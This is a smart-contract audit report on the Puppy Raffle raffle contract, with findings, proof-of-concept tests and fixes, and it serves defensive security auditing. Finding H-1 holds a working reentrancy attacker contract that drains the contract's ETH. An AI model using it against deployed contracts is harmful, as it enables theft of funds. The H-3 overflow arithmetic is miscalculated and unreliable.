![Logo](logo.png)

<h1 align="center">Puppy Raffle Audit Report</h1>

**Prepared by:** Abdul Awal Ibn Rafi ([0xrafiKaji](https://github.com/0xrafiKaji))  
**Assisting Auditors:** None  

- **Audit Type:** Shadow Audit
- **EXP Earned:** None  
- **date:** October 26, 2025

<!-- Your report starts here! -->

Prepared by: [0xrafiKaji](https://github.com/0xrafiKaji)

Lead Auditors: 
- 0xrafiKaji

# Table of Contents
- [Table of Contents](#table-of-contents)
- [Protocol Summary](#protocol-summary)
- [Disclaimer](#disclaimer)
- [Risk Classification](#risk-classification)
- [Audit Details](#audit-details)
  - [Scope](#scope)
  - [Roles](#roles)
  - [Issues found](#issues-found)
- [Findings](#findings)
  - [High](#high)
    - [\[H-1\] Reentrancy Vulnerability in `PuppyRaffle::refundPlayer`](#h-1-reentrancy-vulnerability-in-puppyrafflerefundplayer)
    - [\[H-2\] Weak Randomness in Winner Selection and Rarity Assignment](#h-2-weak-randomness-in-winner-selection-and-rarity-assignment)
    - [\[H-3\] Overflow Vulnerability in `selectWinner` Due to Unchecked Arithmetic in Solidity \<0.8.0](#h-3-overflow-vulnerability-in-selectwinner-due-to-unchecked-arithmetic-in-solidity-080)
    - [\[H-4\] Unsafe Typecasting from uint256 to uint64 in `PuppyRaffle::selectWinner` Leads to Fee Truncation](#h-4-unsafe-typecasting-from-uint256-to-uint64-in-puppyraffleselectwinner-leads-to-fee-truncation)
    - [\[H-5\] Replacing Refunded Player with Zero Address in `PuppyRaffle::refund` Causes `selectWinner` to Revert](#h-5-replacing-refunded-player-with-zero-address-in-puppyrafflerefund-causes-selectwinner-to-revert)
    - [\[H-6\]  Potential Front-Running Attack in `selectWinner` and `refund` Functions](#h-6--potential-front-running-attack-in-selectwinner-and-refund-functions)
  - [Medium](#medium)
    - [\[M-1\] Duplicate check via nested loops in `PuppyRaffle::enterRaffle` causes potential Denial of Service (DoS)](#m-1-duplicate-check-via-nested-loops-in-puppyraffleenterraffle-causes-potential-denial-of-service-dos)
    - [\[M-2\] Missing Input Validation in `PuppyRaffle::enterRaffle` Function](#m-2-missing-input-validation-in-puppyraffleenterraffle-function)
    - [\[M-3\] Incorrect hendling of `Not Found` in `PuppyRaffle::getActivePlayerIndex`](#m-3-incorrect-hendling-of-not-found-in-puppyrafflegetactiveplayerindex)
    - [\[M-4\] Reliance on `block.timestamp` for Raffle End Check is Susceptible to Miner Manipulation](#m-4-reliance-on-blocktimestamp-for-raffle-end-check-is-susceptible-to-miner-manipulation)
    - [\[M-5\] Mishandling of ETH Balance Check in `PuppyRaffle::withdrawFees()`](#m-5-mishandling-of-eth-balance-check-in-puppyrafflewithdrawfees)
    - [\[M-6\] Smart Contract wallet raffle winners without a `receive` or a `fallback` will block the start of a new contest](#m-6-smart-contract-wallet-raffle-winners-without-a-receive-or-a-fallback-will-block-the-start-of-a-new-contest)
  - [Low](#low)
    - [\[L/I-01\] Use of Outdated Solidity Compiler Version](#li-01-use-of-outdated-solidity-compiler-version)
    - [\[L/I-2\] Participants are mislead by the rarity chances.](#li-2-participants-are-mislead-by-the-rarity-chances)
  - [Informational](#informational)
    - [\[I-1\] Insecure Compiler Version Declaration](#i-1-insecure-compiler-version-declaration)
    - [\[I-2\] Missing Zero Address Validation in `PuppyRaffle::constructor` and `PuppyRaffle::changeFeeAddress`](#i-2-missing-zero-address-validation-in-puppyraffleconstructor-and-puppyrafflechangefeeaddress)
    - [\[I-3\] Doesn't follow `CEI` pattern in `PuppyRaffle::selectWinner` function, which is not the best practice.](#i-3-doesnt-follow-cei-pattern-in-puppyraffleselectwinner-function-which-is-not-the-best-practice)
    - [\[I-4\] Avoid the Use of “Magic Numbers”](#i-4-avoid-the-use-of-magic-numbers)
    - [\[1-5\] Unused Internal Function `PuppyRaffle::_isActivePlayer`(DEAD CODE)](#1-5-unused-internal-function-puppyraffle_isactiveplayerdead-code)
    - [\[I-6\] Insufficient Test Coverag](#i-6-insufficient-test-coverag)
  - [Gas](#gas)
    - [\[G-1\] Unoptimized State Variables, unchanged state variable should be declared constant or immutable.](#g-1-unoptimized-state-variables-unchanged-state-variable-should-be-declared-constant-or-immutable)
    - [\[G-2\] Storage Variables in Loops Should Be Cached](#g-2-storage-variables-in-loops-should-be-cached)
    - [\[CI-1\] Inconsistent Naming Conventions Reduce Code Readability](#ci-1-inconsistent-naming-conventions-reduce-code-readability)

# Protocol Summary

This project is to enter a raffle to win a cute dog NFT. The protocol should do the following:

1. Call the `enterRaffle` function with the following parameters:
   1. `address[] participants`: A list of addresses that enter. You can use this to enter yourself multiple times, or yourself and a group of your friends.
2. Duplicate addresses are not allowed
3. Users are allowed to get a refund of their ticket & `value` if they call the `refund` function
4. Every X seconds, the raffle will be able to draw a winner and be minted a random puppy
5. The owner of the protocol will set a feeAddress to take a cut of the `value`, and the rest of the funds will be sent to the winner of the puppy.

# Disclaimer

The Auditryx team makes all effort to find as many vulnerabilities in the code in the given time period, but holds no responsibilities for the findings provided in this document. A security audit by the team is not an endorsement of the underlying business or product. The audit was time-boxed and the review of the code was solely on the security aspects of the Solidity implementation of the contracts.

# Risk Classification

|            |        | Impact |        |     |
| ---------- | ------ | ------ | ------ | --- |
|            |        | High   | Medium | Low |
|            | High   | H      | H/M    | M   |
| Likelihood | Medium | H/M    | M      | M/L |
|            | Low    | M      | M/L    | L   |

We use the [CodeHawks](https://docs.codehawks.com/hawks-auditors/how-to-evaluate-a-finding-severity) severity matrix to determine severity. See the documentation for more details.

# Audit Details 

- Commit Hash: 2a47715b30cf11ca82db148704e67652ad679cd8

## Scope 

```
./src/
--- PuppyRaffle.sol
```
## Roles

Owner - Deployer of the protocol, has the power to change the wallet address to which fees are sent through the `changeFeeAddress` function.
Player - Participant of the raffle, has the power to enter the raffle with the `enterRaffle` function and refund value through `refund` function.

## Issues found

| Severity      | Number of issues found |
| ------------- | ---------------------- |
| High          | 6                      |
| Medium        | 6                      |
| Low           | 2                      |
| Informational | 6                      |
| Gas/CI        | 3                      |
| Total         | 23                     |

# Findings

## High

### [H-1] Reentrancy Vulnerability in `PuppyRaffle::refundPlayer`

**Description:** The `refundPlayer` function in the `PuppyRaffle` contract is vulnerable to reentrancy attacks. This function allows a player to request a refund of their entrance fee by sending a transaction. The vulnerability arises because the contract sends Ether to the player before updating the player's state in the `players` array. If the player is a contract with a fallback or receive function, it can call back into `refundPlayer` before its state is updated, allowing it to withdraw multiple times.

```javascript
function refund(uint256 playerIndex) public {
        address playerAddress = players[playerIndex];
        require(playerAddress == msg.sender, "PuppyRaffle: Only the player can refund");
        require(playerAddress != address(0), "PuppyRaffle: Player already refunded, or is not active");

 @>       payable(msg.sender).sendValue(entranceFee);
 @>       players[playerIndex] = address(0);
        emit RaffleRefunded(playerAddress);
    }
```

**Impact:** High. A malicious contract could exploit this vulnerability to drain the contract's funds by repeatedly calling `refundPlayer` before its state is updated. This could lead to significant financial losses for the contract owner and Leads to total loss of ETH deposited by legitimate players.

**Proof of Concept:** This test demonstrates the reentrancy attack. It deploys a malicious contract that calls `refundPlayer` multiple times before the state is updated, draining the contract's ETH.

>The attacker contract enters the raffle and triggers `PuppyRaffle::refund`. Its fallback re-peatedly calls `ReentrancyAttack::_stealMoney()`, exploiting the external call before
state change.

~ Results from running the test:

-  starting Attacker Contract Balance:  0
-  starting Contract Balance:  4000000000000000000
-  ending Attacker Contract Balance:  5000000000000000000
-  ending Contact Balance:  0


<details>
<summary>PoC Code</summary>
Add the following to the PuppyRaffleTest.t.sol test file

```javascript

function test_reentrancyRefund() public {
        address[] memory players = new address[](4);
        players[0] = playerOne;
        players[1] = playerTwo;
        players[2] = playerThree;
        players[3] = playerFour;
        puppyRaffle.enterRaffle{value: entranceFee * 4}(players);
        
        ReentrancyAttacker attackerContract = new ReentrancyAttacker(puppyRaffle);
        address attackUser = makeAddr("attackUser");
        vm.deal(attackUser, 1 ether);

        uint256 startingAttackContractBalance = address(attackerContract).balance;
        uint256 startingContractBalance = address(puppyRaffle).balance;

        // attack
        vm.prank(attackUser);
        attackerContract.attack{value: entranceFee}();

        console.log("starting Attacker Contract Balance: ", startingAttackContractBalance);
        console.log("starting Contract Balance: ", startingContractBalance);

        console.log("ending Attacker Contract Balance: ", address(attackerContract).balance);
        console.log("ending Contact Balance: ", address(puppyRaffle).balance);
    }

    contract ReentrancyAttacker {
    PuppyRaffle puppyRaffle;
    uint256 entranceFee = 1e18;
    uint256 attackIndex;

    constructor(PuppyRaffle _puppyRaffle) {
        puppyRaffle = _puppyRaffle;
        entranceFee = puppyRaffle.entranceFee();
    }

    function attack() external payable {
        address[] memory players = new address[](1);
        players[0] = address(this);
        puppyRaffle.enterRaffle{value: entranceFee}(players);
        attackIndex = puppyRaffle.getActivePlayerIndex(address(this));
        puppyRaffle.refund(attackIndex);
    }

    function _stealMoney() internal {
        if (address(puppyRaffle).balance >= entranceFee) {
            puppyRaffle.refund(attackIndex);
        }
    }

    receive() external payable {
        _stealMoney();
    }

    fallback() external payable {
        _stealMoney();
    }
}
```
</details>

**Recommended Mitigation:** 

- Apply the Checks-Effects-Interactions pattern: update all state variables before making external
calls.
- Optionally, use OpenZeppelin’s ReentrancyGuard on PuppyRaffle::refund() to prevent
nested calls.

Example fix:

```diff

function refund(uint256 playerIndex) public {
+       // Checks    
        address playerAddress = players[playerIndex];
        require(playerAddress == msg.sender, "PuppyRaffle: Only the player can refund");
        require(playerAddress != address(0), "PuppyRaffle: Player already refunded, or is not active");

+       // Effects
-       payable(msg.sender).sendValue(entranceFee);
+       players[playerIndex] = address(0);
+       emit RaffleRefunded(playerAddress);

+       // Interactions
+       payable(msg.sender).sendValue(entranceFee);
-       players[playerIndex] = address(0);
-       emit RaffleRefunded(playerAddress);
    }

```

---

### [H-2] Weak Randomness in Winner Selection and Rarity Assignment

**Description:**  
The `selectWinner` function in the `PuppyRaffle` contract uses `keccak256(abi.encodePacked(msg.sender, block.timestamp, block.difficulty))` to generate a pseudo-random `winnerIndex` for selecting the raffle winner and `keccak256(abi.encodePacked(msg.sender, block.difficulty))` to determine the rarity of the minted NFT. These sources of randomness are insecure because:  
- `block.timestamp` and `block.difficulty` can be influenced by miners to some extent (e.g., `block.timestamp` within a ~15-second window, `block.difficulty` in certain PoW chains).  
- `msg.sender` is predictable and controlled by the caller, allowing manipulation by choosing when or how to call the function.  
- The use of `keccak256` with these inputs is deterministic and can be precomputed off-chain, enabling attackers to simulate outcomes and only submit transactions yielding favorable results (e.g., winning the raffle or securing a rare NFT).  
This weak randomness undermines the fairness of the raffle and NFT rarity assignment, as malicious actors (miners or participants) can bias the outcome in their favor.

**Impact:**  
High. The weak randomness allows attackers to manipulate winner selection or NFT rarity, compromising the raffle’s fairness and integrity. A malicious participant could repeatedly call `selectWinner` (or simulate calls off-chain) until they achieve a desired outcome, such as winning the raffle or obtaining a legendary NFT. If the attacker is a miner, they could further manipulate `block.timestamp` or `block.difficulty` to influence results, potentially leading to significant financial gains (e.g., winning the prize pool or a high-value NFT). This erodes user trust and could result in substantial losses for honest participants or the protocol.

**Proof of Concept:**  
The relevant code in `selectWinner` is:  

<details>
<summary>PoC Code</summary>

```javascript
uint256 winnerIndex = uint256(keccak256(abi.encodePacked(msg.sender, block.timestamp, block.difficulty))) % players.length;
address winner = players[winnerIndex];
...
uint256 rarity = uint256(keccak256(abi.encodePacked(msg.sender, block.difficulty))) % 100;
if (rarity <= COMMON_RARITY) {
    tokenIdToRarity[tokenId] = COMMON_RARITY;
} else if (rarity <= COMMON_RARITY + RARE_RARITY) {
    tokenIdToRarity[tokenId] = RARE_RARITY;
} else {
    tokenIdToRarity[tokenId] = LEGENDARY_RARITY;
}
```
</details>

- Manipulation Scenario: An attacker can simulate the `keccak256` hash off-chain using the known `msg.sender` (their address), an estimated `block.timestamp`, and `block.difficulty`. They can compute the resulting `winnerIndex` and `rarity` for various inputs and only submit the transaction when the outcome favors them (e.g., they win or get a legendary NFT).
- Miner Attack: If the attacker is a miner, they can adjust `block.timestamp` (within a small range) or, in PoW chains, influence `block.difficulty` to produce a hash that selects them as the winner or grants a high-rarity NFT.
- Reverting Transactions: Since the transaction can revert if the outcome is unfavorable (e.g., via a wrapper contract that checks the result), attackers can repeatedly attempt calls until they achieve the desired outcome, exploiting the transparency of the blockchain.

**Recommended Mitigation:**
Replace the weak randomness with a secure, unpredictable source of randomness, such as Chainlink VRF (Verifiable Random Function), or implement a commit-reveal scheme to prevent precomputation. Chainlink VRF is preferred for its cryptographic security and auditability.

> Example Refactored Code (Using Chainlink VRF v2.5):
<details>
<summary>Code</summary>

```javascript
import "@chainlink/contracts/src/v0.8/vrf/dev/VRFConsumerBaseV2Plus.sol";
import "@chainlink/contracts/src/v0.8/vrf/dev/libraries/VRFV2PlusClient.sol";

contract PuppyRaffle is VRFConsumerBaseV2Plus, ERC721 {
    uint256 public s_requestId;
    address public s_vrfCoordinator = /* Chainlink VRF Coordinator address */;
    bytes32 public s_keyHash = /* Gas lane key hash */;
    uint64 public s_subscriptionId = /* Chainlink subscription ID */;

    constructor(uint256 _entranceFee, address _feeAddress, uint256 _raffleDuration, address vrfCoordinator)
        VRFConsumerBaseV2Plus(vrfCoordinator)
        ERC721("Puppy Raffle", "PR")
    {
        // ... other initialization
    }

    function selectWinner() external {
        require(block.number >= raffleStartBlock + raffleDurationInBlocks, "PuppyRaffle: Raffle not over");
        require(players.length >= 4, "PuppyRaffle: Need at least 4 players");

        // Request random number from Chainlink VRF
        s_requestId = s_vrfCoordinator.requestRandomWords(
            VRFV2PlusClient.RandomWordsRequest({
                keyHash: s_keyHash,
                subId: s_subscriptionId,
                requestConfirmations: 3,
                callbackGasLimit: 200000,
                numWords: 2 // Request two random numbers: one for winner, one for rarity
            })
        );
    }

    function fulfillRandomWords(uint256 /* requestId */, uint256[] memory randomWords) internal override {
        uint256 winnerIndex = randomWords[0] % players.length;
        address winner = players[winnerIndex];

        uint256 totalAmountCollected = players.length * entranceFee;
        uint256 prizePool = (totalAmountCollected * 80) / 100;
        uint256 fee = (totalAmountCollected * 20) / 100;
        totalFees = totalFees + uint256(fee); // Use uint256 to avoid overflow

        uint256 tokenId = totalSupply();
        uint256 rarity = randomWords[1] % 100;
        if (rarity <= COMMON_RARITY) {
            tokenIdToRarity[tokenId] = COMMON_RARITY;
        } else if (rarity <= COMMON_RARITY + RARE_RARITY) {
            tokenIdToRarity[tokenId] = RARE_RARITY;
        } else {
            tokenIdToRarity[tokenId] = LEGENDARY_RARITY;
        }

        delete players;
        raffleStartBlock = block.number;
        previousWinner = winner;

        (bool success,) = winner.call{value: prizePool}("");
        require(success, "PuppyRaffle: Failed to send prize pool to winner");
        _safeMint(winner, tokenId);
    }
}
```
</details>

Additional Recommendations:

- Configure Chainlink VRF with appropriate parameters (e.g., subscription ID, gas lane) and ensure the contract has sufficient LINK tokens.
- Alternatively, implement a commit-reveal scheme where players submit hashed commitments before the raffle ends, then reveal their inputs to generate randomness collectively.
- Document the randomness mechanism and its security properties in the project’s documentation to build user trust.
- Consider pausing raffle entries before calling `selectWinner` to prevent last-minute manipulation attempts.

---

### [H-3] Overflow Vulnerability in `selectWinner` Due to Unchecked Arithmetic in Solidity <0.8.0

**Description:**  
The `selectWinner` function performs arithmetic operations to calculate the `totalAmountCollected`, `prizePool`, and `fee` without overflow protection, as the contract uses Solidity 0.7.6. Prior to Solidity 0.8.0, arithmetic operations (e.g., multiplication and addition) do not automatically revert on overflow, allowing results to wrap around silently. This can lead to incorrect calculations, such as underestimating the prize pool or fees, potentially resulting in financial losses or unfair raffle outcomes. For example, if `players.length * entranceFee` exceeds `type(uint256).max`, the result wraps around to a smaller value, misrepresenting the collected funds.

**Impact:**  
High. An overflow in `totalAmountCollected` could lead to a significantly reduced `prizePool` and `fee`, causing the winner to receive less than intended and the protocol owner to accumulate incorrect fees. This could disrupt the economic model of the raffle, lead to user distrust, or enable exploitation by submitting a large number of players to trigger the overflow. The issue is particularly severe in high-stake raffles with many participants or a high `entranceFee`.

**Proof of Concept:**  
The relevant code in `selectWinner` is:  
```solidity
uint256 totalAmountCollected = players.length * entranceFee;
uint256 prizePool = (totalAmountCollected * 80) / 100;
uint256 fee = (totalAmountCollected * 20) / 100;
```  
- In Solidity 0.7.6, multiplication is unchecked. If `players.length` is sufficiently large (e.g., `2^128` players with `entranceFee = 1 ether`), then `players.length * entranceFee` could exceed `type(uint256).max` (2^256 - 1 ≈ 1.1579e77). For example:  
  - Let `players.length = 2^128` and `entranceFee = 10^18` (1 ether).  
  - `totalAmountCollected = 2^128 * 10^18 ≈ 3.4e38`, which is less than `2^256 - 1` but could overflow in extreme cases with larger values or if `entranceFee` is higher.  
  - If overflow occurs, `totalAmountCollected` wraps around (e.g., to a small value like `totalAmountCollected % 2^256`), leading to incorrect `prizePool` and `fee` calculations.  
- This results in the winner receiving a smaller prize and the protocol owner accumulating incorrect fees, breaking the raffle's intended distribution.

> Add the following to the `PuppyRaffleTest.t.sol` test file.

<details>
<summary>PoC code</summary>

```javascript

function test_TotalFeesOverflow() public {
// Simulate 100 number of players entering the raffle
uint256 numOfPlayers = 100;
address[] memory players = new address[](numOfPlayers);
for (uint256 i = 0; i < numOfPlayers; i++) {
players[i] = address(uint160(i)); // Create unique
addresses
}
puppyRaffle.enterRaffle{value: entranceFee * numOfPlayers}(
players);
vm.warp(block.timestamp + duration + 1);
vm.roll(block.number + 1);
puppyRaffle.selectWinner();
uint256 expectedTotalFees = ((entranceFee * numOfPlayers) * 20)
/ 100;
uint256 actualTotalFees = puppyRaffle.totalFees();
console.log("Expected Total Fees: %s", expectedTotalFees);
console.log("Actual Total Fees: %s", actualTotalFees);
assert(actualTotalFees < expectedTotalFees);
vm.expectRevert();
puppyRaffle.withdrawFees();
// Logs:
// Expected Total Fees: 20000000000000000000(2e19)
// Actual Total Fees: 1553255926290448384(1.553e18)
}

```
</details>

**Recommended Mitigation:**  
Upgrade to Solidity 0.8.0 or later, where arithmetic operations include built-in overflow checks that revert on overflow. Alternatively, use OpenZeppelin's `SafeMath` library (compatible with Solidity 0.7.6) to add explicit overflow checks for all arithmetic operations.  

**Example Refactored Code with SafeMath:**  
```solidity
import "@openzeppelin/contracts/math/SafeMath.sol";

contract PuppyRaffle {
    using SafeMath for uint256;
    // ... other code

    function selectWinner() external {
        require(block.timestamp >= raffleStartTime + raffleDuration, "PuppyRaffle: Raffle not over");
        require(players.length >= 4, "PuppyRaffle: Need at least 4 players");

        uint256 winnerIndex = uint256(keccak256(abi.encodePacked(msg.sender, block.timestamp, block.difficulty))) % players.length;
        address winner = players[winnerIndex];

        uint256 totalAmountCollected = players.length.mul(entranceFee);
        uint256 prizePool = totalAmountCollected.mul(80).div(100);
        uint256 fee = totalAmountCollected.mul(20).div(100);

        totalFees = totalFees + uint64(fee);
        // ... rest of the function
    }
}
```  
If upgrading to Solidity 0.8.0+ is not feasible, ensure all arithmetic operations use `SafeMath` to prevent overflows. Additionally, consider adding upper bounds for `players.length` or `entranceFee` to limit the risk of extreme inputs triggering overflows.

---

### [H-4] Unsafe Typecasting from uint256 to uint64 in `PuppyRaffle::selectWinner` Leads to Fee Truncation

**Description:**  
The `selectWinner` function performs an unsafe typecast from `uint256` to `uint64` when updating `totalFees` with the calculated `fee`. The expression `totalFees = totalFees + uint64(fee)` truncates `fee` to fit within the `uint64` range (maximum value: 2^64 - 1 ≈ 18.446744073709551615 ether). If `fee` exceeds this limit, the higher-order bits are discarded, resulting in an incorrect, smaller value being added to `totalFees`. This is particularly problematic in Solidity 0.7.6, which lacks built-in overflow checks, exacerbating the risk of silent errors in fee accumulation.

**Impact:**  
High. Truncation of `fee` due to the `uint64` cast can lead to significant under-accumulation of `totalFees`, causing the protocol owner to receive less than the intended 20% fee share. For example, a `fee` of 20 ether would be truncated to approximately 1.553255926290448384 ether, resulting in a loss of over 18 ether per raffle. This disrupts the protocol’s economic model, reduces owner revenue, and could lead to disputes or loss of trust among users. In extreme cases, repeated truncations over multiple raffles could result in substantial financial losses.

**Proof of Concept:**  
The vulnerable code in `selectWinner` is:  
```solidity
uint256 totalAmountCollected = players.length * entranceFee;
uint256 fee = (totalAmountCollected * 20) / 100;
totalFees = totalFees + uint64(fee); // Unsafe cast from uint256 to uint64
```  
Consider the following scenario:  
- Assume `players.length = 100` and `entranceFee = 1 ether` (10^18 wei).  
- `totalAmountCollected = 100 * 10^18 = 100 ether`.  
- `fee = (100 * 10^18 * 20) / 100 = 20 ether` (20 * 10^18 wei).  
- `uint64(fee)` truncates 20 * 10^18 to 1553255926290448384 wei (≈1.553255926290448384 ether), as it discards bits beyond the 64th.  
- `totalFees` (a `uint64`) is incremented by this truncated value, leading to a loss of approximately 18.446744073709551616 ether per raffle.  

**Test Case:**  
```solidity
function testFeeTruncation() public {
    // Setup: Deploy contract and enter raffle with large fee
    uint256 entranceFee = 1 ether;
    address[] memory players = new address[](100);
    for (uint256 i = 0; i < 100; i++) {
        players[i] = address(uint160(i + 1));
    }
    vm.deal(address(this), 100 ether);
    puppyRaffle.enterRaffle{value: 100 ether}(players);

    // Record initial totalFees
    uint64 initialTotalFees = puppyRaffle.totalFees();

    // Trigger selectWinner
    vm.warp(block.timestamp + puppyRaffle.raffleDuration() + 1);
    puppyRaffle.selectWinner();

    // Check totalFees
    uint64 finalTotalFees = puppyRaffle.totalFees();
    uint256 expectedFee = (100 ether * 20) / 100; // 20 ether
    uint64 truncatedFee = uint64(expectedFee); // ≈1.553255926290448384 ether
    assertEq(finalTotalFees, initialTotalFees + truncatedFee);
    assertTrue(finalTotalFees < expectedFee); // Demonstrates truncation
}
```  
This test shows that `totalFees` accumulates a truncated value, significantly less than the expected 20 ether.

**Tools Used:**  
Manual audit, Foundry testing framework.

**Recommended Mitigation:**  
Change the `totalFees` state variable from `uint64` to `uint256` to match the type of `fee`, eliminating the need for a cast and preventing truncation. This ensures accurate fee accumulation regardless of the input size.  

**Example Refactored Code:**  
```solidity
uint256 public totalFees = 0; // Changed from uint64 to uint256

function selectWinner() external {
    require(block.timestamp >= raffleStartTime + raffleDuration, "PuppyRaffle: Raffle not over");
    require(players.length >= 4, "PuppyRaffle: Need at least 4 players");
    
    uint256 winnerIndex = uint256(keccak256(abi.encodePacked(msg.sender, block.timestamp, block.difficulty))) % players.length;
    address winner = players[winnerIndex];

    uint256 totalAmountCollected = players.length * entranceFee;
    uint256 prizePool = (totalAmountCollected * 80) / 100;
    uint256 fee = (totalAmountCollected * 20) / 100;
    totalFees = totalFees + fee; // No cast needed
    // ... rest of the function
}
```  
Additionally, consider upgrading to Solidity 0.8.0+ for built-in overflow checks and thoroughly test the updated contract to ensure compatibility with the new `totalFees` type. Document the change in the project’s documentation to clarify the fee accumulation logic.

---

### [H-5] Replacing Refunded Player with Zero Address in `PuppyRaffle::refund` Causes `selectWinner` to Revert

**Relevant GitHub Links**  
- [refund function](https://github.com/Cyfrin/2023-10-Puppy-Raffle/blob/07399f4d02520a2abf6f462c024842e495ca82e4/src/PuppyRaffle.sol#L103)  
- [selectWinner function](https://github.com/Cyfrin/2023-10-Puppy-Raffle/blob/07399f4d02520a2abf6f462c024842e495ca82e4/src/PuppyRaffle.sol#L131)  
- [Prize pool transfer](https://github.com/Cyfrin/2023-10-Puppy-Raffle/blob/07399f4d02520a2abf6f462c024842e495ca82e4/src/PuppyRaffle.sol#L151C9-L151C61)  
- [SafeMint call](https://github.com/Cyfrin/2023-10-Puppy-Raffle/blob/07399f4d02520a2abf6f462c024842e495ca82e4/src/PuppyRaffle.sol#L153)

**Description:**  
The `refund` function in the `PuppyRaffle` contract replaces a refunded player's address in the `players` array with `address(0)` instead of removing the player entirely. This keeps the `players` array length unchanged, treating `address(0)` as a valid participant. In the `selectWinner` function, this causes two critical issues:  
1. The `prizePool` calculation (`totalAmountCollected = players.length * entranceFee`) assumes all players have paid the `entranceFee`, overestimating the contract’s balance if players have refunded. This leads to an attempt to transfer more funds than available, causing the transfer to revert.  
2. If `address(0)` is selected as the winner (possible due to weak randomness), the `_safeMint` call will revert, as the ERC721 standard disallows minting to the zero address.  
These issues render the `selectWinner` function inoperable after any refund, halting the raffle.

**Impact:**  
High. The presence of `address(0)` in the `players` array after a refund causes `selectWinner` to consistently revert, effectively breaking the core functionality of the raffle. Users cannot receive prizes or NFTs, and the protocol becomes unusable until manually fixed, leading to loss of user trust and potential abandonment of the platform. While users can still refund their entrance fees, the inability to complete the raffle undermines the protocol’s purpose and could result in reputational and financial damage.

**Proof of Concept:**  
The vulnerable code in `refund` is:  
```solidity
players[playerIndex] = address(0);
```  
In `selectWinner`:  
```solidity
uint256 totalAmountCollected = players.length * entranceFee;
uint256 prizePool = (totalAmountCollected * 80) / 100;
(bool success,) = winner.call{value: prizePool}("");
require(success, "PuppyRaffle: Failed to send prize pool to winner");
_safeMint(winner, tokenId);
```  
If a player refunds:  
- `players[playerIndex]` is set to `address(0)`, but `players.length` remains unchanged.  
- In `selectWinner`, `totalAmountCollected` is calculated using the full `players.length`, including refunded slots, leading to an inflated `prizePool`.  
- The transfer to `winner` reverts if the contract’s balance is less than `prizePool` (since refunded funds are no longer held).  
- If `address(0)` is selected as `winner`, `_safeMint` reverts with "ERC721: mint to the zero address."  

**Test Case:**  
```solidity
function testWinnerSelectionRevertsAfterRefund() public {
    // Setup: Enter 4 players
    address[] memory players = new address[](4);
    players[0] = address(1);
    players[1] = address(2);
    players[2] = address(3);
    players[3] = address(4);
    vm.deal(address(this), 4 ether);
    puppyRaffle.enterRaffle{value: 4 ether}(players);

    // Refund player at index 3
    vm.prank(address(4));
    puppyRaffle.refund(3);

    // Advance time to end raffle
    vm.warp(block.timestamp + puppyRaffle.raffleDuration() + 1);

    // Expect revert due to insufficient funds
    vm.expectRevert("PuppyRaffle: Failed to send prize pool to winner");
    puppyRaffle.selectWinner();

    // Add funds to bypass balance issue, but expect revert on mint
    vm.deal(address(puppyRaffle), 10 ether);
    vm.expectRevert("ERC721: mint to the zero address");
    puppyRaffle.selectWinner();
}
```

**Tools Used:**  
- Foundry
- Manual audit

**Recommended Mitigation:**  
Instead of setting `players[playerIndex]` to `address(0)`, remove the player from the `players` array by swapping with the last element and reducing the array length. This ensures `players.length` accurately reflects active participants and prevents `address(0)` from being a valid winner.  

**Example Refactored Code:**  
```solidity
function refund(uint256 playerIndex) public {
    address playerAddress = players[playerIndex];
    require(playerAddress == msg.sender, "PuppyRaffle: Only the player can refund");
    require(playerAddress != address(0), "PuppyRaffle: Player already refunded, or is not active");

    payable(msg.sender).sendValue(entranceFee);

    // Swap and pop to remove player
    players[playerIndex] = players[players.length - 1];
    players.pop();

    emit RaffleRefunded(playerAddress);
}
```  
Additionally, consider adding a check in `selectWinner` to ensure the contract’s balance is sufficient for the `prizePool` transfer. Update documentation to clarify that refunds reduce the active player count, ensuring transparency for users and developers.

---

### [H-6]  Potential Front-Running Attack in `selectWinner` and `refund` Functions
				
**Relevant GitHub Links**
	
https://github.com/Cyfrin/2023-10-Puppy-Raffle/blame/e01ef1124677fb78249602a171b994e1f48a1298/src/PuppyRaffle.sol#L125

https://github.com/Cyfrin/2023-10-Puppy-Raffle/blame/e01ef1124677fb78249602a171b994e1f48a1298/src/PuppyRaffle.sol#L96


**Description:** 
Malicious actors can watch any `selectWinner` transaction and front-run it with a transaction that calls `refund` to avoid participating in the raffle if he/she is not the winner or even to steal the owner fess utilizing the current calculation of the `totalAmountCollected` variable in the `selectWinner` function. 


**Vulnerability Details:** 
The PuppyRaffle smart contract is vulnerable to potential front-running attacks in both the `selectWinner` and `refund` functions. Malicious actors can monitor transactions involving the `selectWinner` function and front-run them by submitting a transaction calling the `refund` function just before or after the `selectWinner` transaction. This malicious behavior can be leveraged to exploit the raffle in various ways. Specifically, attackers can:

1. **Attempt to Avoid Participation:** If the attacker is not the intended winner, they can call the `refund` function before the legitimate winner is selected. This refunds the attacker's entrance fee, allowing them to avoid participating in the raffle and effectively nullifying their loss.

2. **Steal Owner Fees:** Exploiting the current calculation of the `totalAmountCollected` variable in the `selectWinner` function, attackers can execute a front-running transaction, manipulating the prize pool to favor themselves. This can result in the attacker claiming more funds than intended, potentially stealing the owner's fees (`totalFees`).

**Impact:**  

- Medium: The potential front-running attack might lead to undesirable outcomes, including avoiding participation in the raffle and stealing the owner's fees (`totalFees`). These actions can result in significant financial losses and unfair manipulation of the contract.

**Tools Used:**  
- Manual review of the smart contract code.

**Recommended Mitigation:**
To mitigate the potential front-running attacks and enhance the security of the PuppyRaffle contract, consider the following recommendations:

- Implement Transaction ordering dependence (TOD) to prevent front-running attacks. This can be achieved by applying time locks in which participants can only call the `refund` function after a certain period of time has passed since the `selectWinner` function was called. This would prevent attackers from front-running the `selectWinner` function and calling the `refund` function before the legitimate winner is selected.

---

## Medium

### [M-1] Duplicate check via nested loops in `PuppyRaffle::enterRaffle` causes potential Denial of Service (DoS)

**Description:**  
The `PuppyRaffle::enterRaffle` function attempts to prevent duplicate entries by looping through the entire `players` array and comparing each new player with all existing players. This creates a **nested O(n²) loop**, meaning the number of checks grows quadratically as the array size increases.  

As more users join the raffle, gas costs rise sharply. Eventually, this function may become **too expensive to execute**, effectively preventing new participants from entering (DoS). 

```javascript

// @audit Dos Attack: The following nested loop causes O(n^2) complexity
 @>       for (uint256 i = 0; i < players.length - 1; i++) {
            for (uint256 j = i + 1; j < players.length; j++) {
              require(players[i] != players[j], "PuppyRaffle: Duplicate player");
            }
        }
```
> Additionally, the duplicate check does not prevent users from entering multiple times using new wallet addresses, making the cost of this check unnecessary compared to the limited security it provides.

**Impact:**  
1. **Gas inefficiency**: Entrants later in the raffle pay much higher gas fees than earlier ones.  
2. **DoS vulnerability**: At some point, gas usage could exceed block limits, preventing new players from entering.  
